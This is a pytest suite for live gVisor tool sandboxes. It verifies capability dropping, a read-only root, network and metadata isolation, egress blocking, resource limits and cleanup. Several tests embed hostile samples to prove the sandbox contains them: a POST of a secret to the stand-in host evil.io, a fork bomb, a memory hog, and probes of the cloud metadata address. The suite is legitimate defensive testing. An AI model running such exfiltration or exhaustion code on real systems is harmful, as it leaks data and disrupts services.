"""Live sandbox suite (M4): hardening, isolation and egress of the real gVisor sandboxes.

Needs `make up`; run with `make test-sandbox` (never in CI: marker `sandbox`). That target
recreates the firewall and sandboxmgr with WARDEN_DEV_SANDBOX_PROBES=1 (the dev-only routes
POST /v1/debug/sandbox-probe and POST /v1/debug/exec exist only then) and WARDEN_SANDBOX_IDLE=30s,
and puts both back to the defaults afterwards.

Sandboxes have no DNS, so "no internet" is probed with an IP as well as a name.
"""

import asyncio
import base64
import json
import os
import subprocess
import time
import uuid
from collections.abc import AsyncIterator
from pathlib import Path
from typing import Any

import asyncpg
import httpx
import pytest
from warden_common.service_token import mint

pytestmark = pytest.mark.sandbox

ROOT = Path(__file__).resolve().parents[2]
PROBES = Path(__file__).parent / "probes"
DEFAULT_URL = "postgres://warden:warden-dev-only@localhost:5432/warden?sslmode=disable"


def _env_file(path: Path) -> dict[str, str]:
    if not path.exists():
        return {}
    pairs = (ln.split("=", 1) for ln in path.read_text().splitlines() if "=" in ln)
    return {k.strip(): v.strip().strip("'\"") for k, v in pairs if not k.startswith("#")}


_FILES = {
    **_env_file(ROOT / "env.example"),
    **_env_file(ROOT / ".env"),
    **_env_file(ROOT / ".env.local"),
}
# conftest.py of other packages may set WARDEN_SERVICE_SECRET=test-secret: not the stack's secret
ENV = {**_FILES, **{k: v for k, v in os.environ.items() if v != "test-secret"}}
FIREWALL = f"http://127.0.0.1:{ENV.get('FIREWALL_HOST_PORT', '18080')}"
SECRETS = {
    c: ENV.get(f"WARDEN_SERVICE_SECRET_{c.upper()}", "")
    for c in ("cli", "api", "egress", "firewall")
}
COMPOSE = [
    "docker",
    "compose",
    *(
        a
        for f in ("env.example", ".env", ".env.local")
        if (ROOT / f).exists()
        for a in ("--env-file", f)
    ),
]
IDLE_SECONDS = 30  # WARDEN_SANDBOX_IDLE set by `make test-sandbox`


def sh(*cmd: str, merge_stderr: bool = False) -> str:
    r = subprocess.run(list(cmd), cwd=ROOT, capture_output=True, text=True, check=False)
    assert r.returncode == 0, f"{' '.join(cmd)}: {r.stdout}{r.stderr}"
    return (r.stdout + r.stderr if merge_stderr else r.stdout).strip()


def compose(*args: str) -> str:
    return sh(*COMPOSE, *args)


def container_ip(container: str, network: str) -> str:
    fmt = "{{(index .NetworkSettings.Networks " + json.dumps(network) + ").IPAddress}}"
    return sh("docker", "inspect", "-f", fmt, container)


def service_ip(service: str, network: str) -> str:
    return container_ip(compose("ps", "-q", service), network)


def project_network(name: str) -> str:
    """The compose network `name` of this stack (project prefix from a service's own label)."""
    cid = compose("ps", "-q", "firewall")
    project = sh(
        "docker", "inspect", "-f", '{{index .Config.Labels "com.docker.compose.project"}}', cid
    )
    return f"{project}_{name}"


def probe_source(name: str) -> str:
    return (PROBES / name).read_text()


@pytest.fixture(scope="module", autouse=True)
def stack() -> None:
    assert all(SECRETS.values()), "WARDEN_SERVICE_SECRET_<CALLER> is not set (env.example / .env)"


@pytest.fixture
async def pool() -> AsyncIterator[asyncpg.Pool]:
    url = os.environ.get("WARDEN_DATABASE_URL", DEFAULT_URL).replace("@postgres:", "@localhost:")
    p = await asyncpg.create_pool(url, min_size=1, max_size=3)
    yield p
    await p.close()


@pytest.fixture
async def fw() -> AsyncIterator[httpx.AsyncClient]:
    async with httpx.AsyncClient(base_url=FIREWALL, timeout=200) as c:
        yield c


def hdr(caller: str = "cli") -> dict[str, str]:
    return {"Authorization": f"Bearer {mint(SECRETS[caller], caller, 'firewall')}"}


class Env:
    """Creates run rows (the api's job in a real run) and probes inside their sandboxes."""

    def __init__(self, pool: asyncpg.Pool, fw: httpx.AsyncClient) -> None:
        self.pool, self.fw, self.runs = pool, fw, []

    async def run(self) -> str:
        rid = "sbt-" + uuid.uuid4().hex[:16]
        await self.pool.execute(
            """INSERT INTO runs (id, agent_id, user_id, policy_bundle_sha)
               VALUES ($1, 'agent:ops-assistant', 'priya', decode(repeat('00', 32), 'hex'))""",
            rid,
        )
        self.runs.append(rid)
        return rid

    async def probe(self, run: str, server: str, *argv: str) -> dict[str, Any]:
        r = await self.fw.post(
            "/v1/debug/sandbox-probe",
            json={"run_id": run, "server": server, "argv": list(argv)},
            headers=hdr(),
        )
        assert r.status_code == 200, f"probe {argv[:3]}: {r.status_code} {r.text}"
        return r.json()

    async def py(self, run: str, server: str, script: str, *args: str) -> dict[str, Any]:
        return await self.probe(run, server, "python", "-c", probe_source(script), *args)

    async def code(self, run: str, code: str, call: str = "c1") -> dict[str, Any]:
        r = await self.fw.post(
            "/v1/debug/sandbox-probe",
            json={"run_id": run, "call_id": call, "code": code},
            headers=hdr(),
        )
        assert r.status_code == 200, f"{r.status_code} {r.text}"
        return r.json()

    async def containers(self, run: str) -> list[str]:
        out = sh("docker", "ps", "-aq", "--filter", f"label=warden.run={run}")
        return out.split()

    async def release(self, run: str) -> None:
        await self.fw.post(f"/v1/runs/{run}/end", headers=hdr("api"))


@pytest.fixture
async def env(pool: asyncpg.Pool, fw: httpx.AsyncClient) -> AsyncIterator[Env]:
    e = Env(pool, fw)
    yield e
    for r in e.runs:
        await e.release(r)


def out_of(r: dict[str, Any]) -> str:
    return r["stdout"] + r["stderr"]


# --- runtime ------------------------------------------------------------------------------


async def test_runtime_is_runsc(fw: httpx.AsyncClient) -> None:
    r = await fw.get("/readyz")
    assert r.status_code == 200, r.text
    assert r.json()["sandbox_runtime"] == "runsc"


# --- network ------------------------------------------------------------------------------

TOOL_SERVERS = ["weather", "mail"]  # tool-readonly and tool-egress profiles
# The one peer each profile may reach (its ExtraHosts entry): the positive control of tcp.py.
CONTROL = {"weather": ("mock-backend", "8100"), "mail": ("egress", "3128")}


def host_ip() -> str:
    """The Colima host address host.lima.internal resolves to, taken from the edge relay."""
    out = compose("exec", "-T", "edge", "getent", "hosts", "host.lima.internal")
    ip = out.split()[0]
    assert ip.count(".") == 3, out
    return ip


async def blocked(env: "Env", run: str, server: str, host: str, port: str) -> dict[str, Any]:
    """TCP-probe host:port from the sandbox; assert BLOCKED (timeout/unreachable) with a control."""
    r = await env.py(run, server, "tcp.py", *CONTROL[server], host, port)
    assert "CONTROL_OK" in r["stdout"], f"probe control failed (broken probe): {r}"
    assert r["exit_code"] == 1 and "BLOCKED" in r["stdout"], f"{host}:{port} not blocked: {r}"
    return r


@pytest.mark.parametrize("server", TOOL_SERVERS)
async def test_tool_sandbox_no_internet(env: Env, server: str) -> None:
    run = await env.run()
    await blocked(env, run, server, "1.1.1.1", "443")
    name = await env.py(run, server, "tcp.py", *CONTROL[server], "example.com", "443")
    assert name["exit_code"] == 4 and "gaierror" in name["stdout"], name  # no DNS: not resolvable
    res = await env.py(run, server, "resolve.py", "example.com")
    assert res["exit_code"] == 1, res


@pytest.mark.parametrize("server", TOOL_SERVERS)
async def test_tool_sandbox_no_metadata(env: Env, server: str) -> None:
    await blocked(env, await env.run(), server, "169.254.169.254", "80")


@pytest.mark.parametrize("server", TOOL_SERVERS)
async def test_tool_sandbox_no_host(env: Env, pool: asyncpg.Pool, server: str) -> None:
    """The host's real address (what host.lima.internal resolves to) and the run network's gateway,
    on Ollama's port and others. A refusal would mean the address answered, so it fails the test."""
    run = await env.run()
    ip = host_ip()
    for port in ("11434", "22", "8000"):
        await blocked(env, run, server, ip, port)
    net = await pool.fetchval("SELECT network FROM sandbox_executions WHERE run_id = $1", run)
    subnet = sh("docker", "network", "inspect", "-f", "{{(index .IPAM.Config 0).Subnet}}", net)
    gateway = subnet.split("/")[0].rsplit(".", 1)[0] + ".1"  # the bridge address on the VM
    assert gateway.count(".") == 3, gateway
    # The bridge gateway is the Colima VM itself, where sshd listens on :22 (before the networks were
    # created in gateway_mode isolated it connected). Docker now REJECTs traffic to that address, so a
    # refusal is expected here: what must never happen is a connection.
    for port in ("22", "11434", "80"):
        r = await env.py(run, server, "tcp.py", *CONTROL[server], gateway, port)
        assert "CONTROL_OK" in r["stdout"], r
        assert "REACHABLE connected" not in r["stdout"] and r["exit_code"] in (1, 3), (port, r)


@pytest.mark.parametrize("server", TOOL_SERVERS)
async def test_tool_sandbox_no_core(env: Env, server: str) -> None:
    run = await env.run()
    core = project_network("core")
    for svc, port in (("postgres", 5432), ("redis", 6379), ("gateway", 4000)):
        await blocked(env, run, server, service_ip(svc, core), str(port))
        by_name = await env.py(run, server, "tcp.py", *CONTROL[server], svc, str(port))
        assert by_name["exit_code"] == 4 and "gaierror" in by_name["stdout"], (svc, by_name)


async def sandbox_ids(pool: asyncpg.Pool, run: str) -> list[asyncpg.Record]:
    return await pool.fetch(
        "SELECT id, container_id, ended_at, killed_reason FROM sandbox_executions WHERE run_id = $1",
        run,
    )


async def test_runs_isolated(env: Env, pool: asyncpg.Pool) -> None:
    """Review Focus 2: run A's sandbox can neither resolve nor reach run B's sandbox."""
    a, b = await env.run(), await env.run()
    await env.py(a, "mail", "resolve.py", "localhost")
    await env.py(b, "mail", "resolve.py", "localhost")  # both sandboxes now exist
    row_a = await pool.fetchrow("SELECT id FROM sandbox_executions WHERE run_id = $1", a)
    row_b = await pool.fetchrow(
        "SELECT id, container_id FROM sandbox_executions WHERE run_id = $1", b
    )
    assert row_a and row_b and row_a["id"] != row_b["id"]
    net_b = await pool.fetchval("SELECT network FROM sandbox_executions WHERE run_id = $1", b)
    assert net_b != await pool.fetchval(
        "SELECT network FROM sandbox_executions WHERE run_id = $1", a
    )
    b_ip = container_ip(row_b["container_id"], net_b)
    by_name = await env.py(a, "mail", "resolve.py", row_b["id"])  # B's per-sandbox alias
    assert by_name["exit_code"] == 1, by_name
    by_tool_name = await env.py(a, "mail", "resolve.py", "tool-mail")
    assert by_tool_name["exit_code"] == 1, by_tool_name
    await blocked(env, a, "mail", b_ip, "8200")  # B's real tool port: blocked, not refused


def parse_kv(text: str) -> dict[str, str]:
    return dict(ln.split("=", 1) for ln in text.splitlines() if "=" in ln)


async def test_write_outside_tmpfs_fails_nonroot_nocaps(env: Env, pool: asyncpg.Pool) -> None:
    run = await env.run()
    for server in TOOL_SERVERS:
        # 1. the main process (PID 1) of the sandbox, not the exec'd probe
        p1 = await env.py(run, server, "pid1.py")
        st = parse_kv(p1["stdout"])
        assert p1["exit_code"] == 0, p1
        assert st["uid"] != "0", p1
        assert int(st["CapEff"], 16) == 0 and int(st["CapBnd"], 16) == 0, p1  # CapDrop ALL
        assert int(st["CapPrm"], 16) == 0, p1
        assert st["NoNewPrivs"] == "1", p1
        # 2. what the container was created with (docker inspect of the sandbox's container)
        cid = await pool.fetchval(
            "SELECT container_id FROM sandbox_executions WHERE run_id = $1 AND server = $2 "
            "AND ended_at IS NULL",
            run,
            server,
        )
        info = json.loads(sh("docker", "inspect", cid))[0]
        hc = info["HostConfig"]
        assert hc["CapDrop"] == ["ALL"], hc["CapDrop"]
        assert info["Config"]["User"] not in ("", "0", "root"), info["Config"]["User"]
        assert hc["ReadonlyRootfs"] is True
        assert hc["Privileged"] is False
        assert hc["Runtime"] == "runsc", hc["Runtime"]
        assert "no-new-privileges" in "".join(hc["SecurityOpt"] or []), hc["SecurityOpt"]
        assert not hc.get("Binds"), hc.get("Binds")
        assert not [m for m in info["Mounts"] if m["Type"] == "bind"], info["Mounts"]
        # 3. behaviour: the read-only root and no Docker socket
        r = await env.py(run, server, "hardening.py")
        lines = parse_kv(r["stdout"])
        assert r["exit_code"] == 0, r
        assert lines["write /etc/x"].startswith("denied"), r
        assert lines["write /usr/x"].startswith("denied"), r
        assert lines["docker.sock"] == "False", r
    code = (
        "import os\n"
        "st = dict(l.split(':\\t', 1) for l in open('/proc/self/status').read().splitlines() if ':\\t' in l)\n"
        "print('uid', os.getuid(), 'eff', int(st['CapEff'], 16), 'bnd', int(st['CapBnd'], 16),"
        " 'nnp', st.get('NoNewPrivs', '?').strip())\n"
        "try:\n    open('/etc/x', 'w')\nexcept OSError as e:\n    print('etc denied', type(e).__name__)\n"
        "open('/work/ok', 'w').write('x')\nprint('work ok')\n"
    )
    px = await env.code(run, code, "hard")
    text = json_text(px["stdout_b64"])
    assert "etc denied" in text and "work ok" in text, (text, px)
    first = text.splitlines()[0].split()  # uid <n> eff <n> bnd <n> nnp <n>
    assert first[1] != "0" and first[3] == "0" and first[5] == "0" and first[7] == "1", text


def json_text(b64: str) -> str:
    return base64.b64decode(b64).decode("utf-8", "replace")


# --- pyexec -------------------------------------------------------------------------------


async def test_pyexec_evil_post_fails_and_logged(env: Env, pool: asyncpg.Pool) -> None:
    run = await env.run()
    code = (
        "import urllib.request\n"
        "req = urllib.request.Request('https://evil.io', data=b'secret-9f31', method='POST')\n"
        "urllib.request.urlopen(req, timeout=8)\n"
    )
    r = await env.code(run, code, "evil1")
    stderr = json_text(r["stderr_b64"])
    assert r["exit_code"] != 0, r
    assert "URLError" in stderr, stderr  # a network error, not an import or syntax error
    logs = sh("docker", "logs", compose("ps", "-q", "evil-io"), merge_stderr=True)
    assert "secret-9f31" not in logs
    rows = await pool.fetch(
        "SELECT ended_at, exit_code FROM sandbox_executions WHERE run_id = $1 AND id LIKE 'exec-evil1-%'",
        run,
    )
    assert len(rows) == 1 and rows[0]["ended_at"] is not None and rows[0]["exit_code"] != 0, rows
    assert await env.containers(run) == []


async def killed(env: Env, pool: asyncpg.Pool, code: str, call: str) -> tuple[dict[str, Any], str]:
    run = await env.run()
    r = await env.code(run, code, call)
    row = await pool.fetchrow(
        "SELECT ended_at, killed_reason FROM sandbox_executions WHERE run_id = $1 AND id LIKE $2",
        run,
        f"exec-{call}-%",
    )
    assert row and row["ended_at"] is not None, row
    assert await env.containers(run) == []
    return r, row["killed_reason"]


async def test_fork_bomb_pids(env: Env, pool: asyncpg.Pool) -> None:
    code = "import os, time\nwhile True:\n    os.fork()\n"
    r, reason = await killed(env, pool, code, "fork1")
    assert r["killed_reason"] == "pids" and reason == "pids", (r, reason)


async def test_memory_hog_oom(env: Env, pool: asyncpg.Pool) -> None:
    code = "b = []\nwhile True:\n    b.append(bytearray(64 * 1024 * 1024))\n"
    r, reason = await killed(env, pool, code, "oom1")
    assert r["killed_reason"] == "oom" and reason == "oom", (r, reason)


async def test_infinite_loop_timeout(env: Env, pool: asyncpg.Pool) -> None:
    r, reason = await killed(env, pool, "while True:\n    pass\n", "loop1")
    assert r["killed_reason"] == "timeout" and reason == "timeout", (r, reason)


# --- egress -------------------------------------------------------------------------------


async def eventually(check: Any, what: str, timeout: float = 30.0) -> Any:
    deadline = time.monotonic() + timeout
    while True:
        got = await check()
        if got:
            return got
        assert time.monotonic() < deadline, f"timed out waiting for {what}"
        await asyncio.sleep(0.5)


async def test_egress_block_halts_run(env: Env, pool: asyncpg.Pool) -> None:
    run = await env.run()
    ok = await env.py(run, "mail", "fetch.py", "http://mail.acme.test:8100/healthz")
    assert "STATUS" in ok["stdout"] or "HTTPERROR 404" in ok["stdout"], (
        ok
    )  # allowlisted: reaches it
    # evil.io is not on mail's allowlist. The halt tears the sandbox down, so the probe call itself
    # may fail with the container gone: only the recorded outcome counts.
    await env.fw.post(
        "/v1/debug/sandbox-probe",
        json={
            "run_id": run,
            "server": "mail",
            "argv": ["python", "-c", probe_source("fetch.py"), "http://evil.io/"],
        },
        headers=hdr(),
    )

    async def blocked() -> list[asyncpg.Record]:
        return await pool.fetch(
            """SELECT e.allowed, e.dest_host, e.reason FROM egress_events e
               JOIN sandbox_executions s ON s.id = e.sandbox_execution_id
               WHERE s.run_id = $1 AND NOT e.allowed""",
            run,
        )

    events = await eventually(blocked, "a denied egress event")
    assert events[0]["dest_host"].rstrip(".") == "evil.io", events
    status = await eventually(
        lambda: pool.fetchval(
            "SELECT status::text FROM runs WHERE id = $1 AND status = 'halted'", run
        ),
        "run halted",
    )
    assert status == "halted"
    sec = await pool.fetch(
        "SELECT details FROM security_events WHERE run_id = $1 AND kind = 'egress_blocked'", run
    )
    assert len(sec) >= 1 and json.loads(sec[0]["details"])["host"].rstrip(".") == "evil.io", sec

    async def gone() -> bool:
        return await env.containers(run) == []

    await eventually(gone, "the run's containers to be removed")
    rows = await sandbox_ids(pool, run)
    assert rows and all(r["ended_at"] is not None for r in rows), rows
    outbox = json.loads(
        compose(
            "exec",
            "-T",
            "mock-backend",
            "python",
            "-c",
            "import urllib.request as u;print(u.urlopen('http://127.0.0.1:8100/admin/outbox',timeout=5).read().decode())",
        )
    )
    assert "evil.io" not in json.dumps(outbox)


# --- manager ------------------------------------------------------------------------------

MGR_CALL = """
import json, sys, urllib.request, urllib.error, os
from warden_common.service_token import mint
caller, path, body, method = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
tok = mint(os.environ["WARDEN_SERVICE_SECRET"], caller, "sandboxmgr")
req = urllib.request.Request("http://sandboxmgr:8300" + path, data=body.encode() if method == "POST" else None, method=method,
    headers={"Authorization": "Bearer " + tok, "Content-Type": "application/json"})
try:
    r = urllib.request.urlopen(req, timeout=60)
    print(json.dumps({"status": r.status, "body": r.read().decode()}))
except urllib.error.HTTPError as e:
    print(json.dumps({"status": e.code, "body": e.read().decode()}))
"""


def manager(
    caller: str, path: str, body: dict[str, Any], method: str = "POST"
) -> tuple[int, dict[str, Any]]:
    """Call the manager from inside the stack (it publishes no port): the api container is on core."""
    out = compose(
        "exec",
        "-T",
        "-e",
        f"WARDEN_SERVICE_SECRET={SECRETS[caller]}",  # the caller's own key (the api image has the code)
        "api",
        "python",
        "-c",
        MGR_CALL,
        caller,
        path,
        json.dumps(body),
        method,
    )
    r = json.loads(out)
    try:
        return r["status"], json.loads(r["body"])
    except json.JSONDecodeError:  # the mux's own 404 is plain text
        return r["status"], {"text": r["body"]}


async def test_manager_refusals(pool: asyncpg.Pool) -> None:
    run = "sbt-ref-" + uuid.uuid4().hex[:8]
    status, _ = manager("api", "/v1/sandboxes", {"run_id": run, "server": "weather"})
    assert status in (401, 403), "only the firewall service may call the manager"
    status, body = manager(
        "firewall", "/v1/sandboxes", {"run_id": run, "server": "weather", "privileged": True}
    )
    assert status == 400, (status, body)  # unknown field: requests never carry Docker flags
    status, body = manager("firewall", "/v1/sandboxes", {"run_id": run, "server": "no-such-server"})
    assert status == 404 and body["code"] == "UNKNOWN_SERVER", (status, body)
    # a server whose pinned image ID is not present locally: refused, never pulled
    await pool.execute(
        """INSERT INTO tool_servers (id, name, transport, image_digest, sandbox_profile_id, owner_id)
           VALUES ('zz-unpinned', 'zz-unpinned', 'streamable_http', $1, 'tool-readonly', 'sec')""",
        "sha256:" + "0" * 64,
    )
    try:
        status, body = manager(
            "firewall", "/v1/sandboxes", {"run_id": run, "server": "zz-unpinned"}
        )
        assert status == 409 and body["code"] == "IMAGE_NOT_PINNED", (status, body)
    finally:
        await pool.execute("DELETE FROM tool_servers WHERE id = 'zz-unpinned'")
    assert (
        await pool.fetchval("SELECT count(*) FROM sandbox_executions WHERE run_id = $1", run) == 0
    )


# --- cleanup ------------------------------------------------------------------------------


async def test_cleanup_after_run_and_idle(env: Env, pool: asyncpg.Pool) -> None:
    # run end: the sandboxes of the run are gone and their rows closed
    ended = await env.run()
    await env.py(ended, "weather", "resolve.py", "localhost")
    await env.py(ended, "mail", "resolve.py", "localhost")
    assert len(await env.containers(ended)) == 2
    r = await env.fw.post(f"/v1/runs/{ended}/end", headers=hdr("api"))
    assert r.status_code == 200, r.text

    async def ended_gone() -> bool:  # containers go first, then the network, then the row closes
        rows = await sandbox_ids(pool, ended)
        return await env.containers(ended) == [] and all(x["ended_at"] for x in rows)

    await eventually(ended_gone, "containers removed and rows closed at run end")
    nets = sh("docker", "network", "ls", "-q", "--filter", f"label=warden.run={ended}")
    assert nets == ""

    # idle: nothing touches this sandbox, the reaper (WARDEN_SANDBOX_IDLE=30s) removes it
    idle = await env.run()
    await env.py(idle, "weather", "resolve.py", "localhost")
    assert len(await env.containers(idle)) == 1

    async def idle_gone() -> bool:
        rows = await sandbox_ids(pool, idle)
        return await env.containers(idle) == [] and bool(rows) and all(x["ended_at"] for x in rows)

    await eventually(idle_gone, "idle reaper", timeout=IDLE_SECONDS + 45)


async def test_probe_route_only_for_cli_and_flag_visible(fw: httpx.AsyncClient) -> None:
    body = {"run_id": "r", "server": "weather", "argv": []}  # invalid on purpose: never executes
    for caller in ("api", "egress"):
        r = await fw.post(
            "/v1/debug/sandbox-probe",
            json=body,
            headers={"Authorization": f"Bearer {mint(SECRETS[caller], caller, 'firewall')}"},
        )
        assert r.status_code == 403, (caller, r.status_code, r.text)
    r = await fw.post("/v1/debug/sandbox-probe", json=body)
    assert r.status_code == 401, r.text
    assert (await fw.get("/readyz")).json()["debug_probes"] is True  # visible while on
    status, mgr = manager("firewall", "/readyz", {}, "GET")
    assert status == 200 and mgr["debug_probes"] is True, mgr


@pytest.mark.skipif(
    os.environ.get("SANDBOX_PROBES_OFF") != "1", reason="run by make test-sandbox after restore"
)
async def test_debug_probes_off_after_restore(fw: httpx.AsyncClient) -> None:
    """Last step of make test-sandbox: the flags are back to off and both routes are gone."""
    assert (await fw.get("/readyz")).json()["debug_probes"] is False
    status, mgr = manager("firewall", "/readyz", {}, "GET")
    assert status == 200 and mgr["debug_probes"] is False, mgr
    r = await fw.post(
        "/v1/debug/sandbox-probe",
        json={"run_id": "r", "server": "weather", "argv": []},
        headers=hdr(),
    )
    assert r.status_code == 404, r.text
    status, _ = manager(
        "firewall", "/v1/debug/exec", {"run_id": "r", "server": "weather", "argv": []}
    )
    assert status == 404
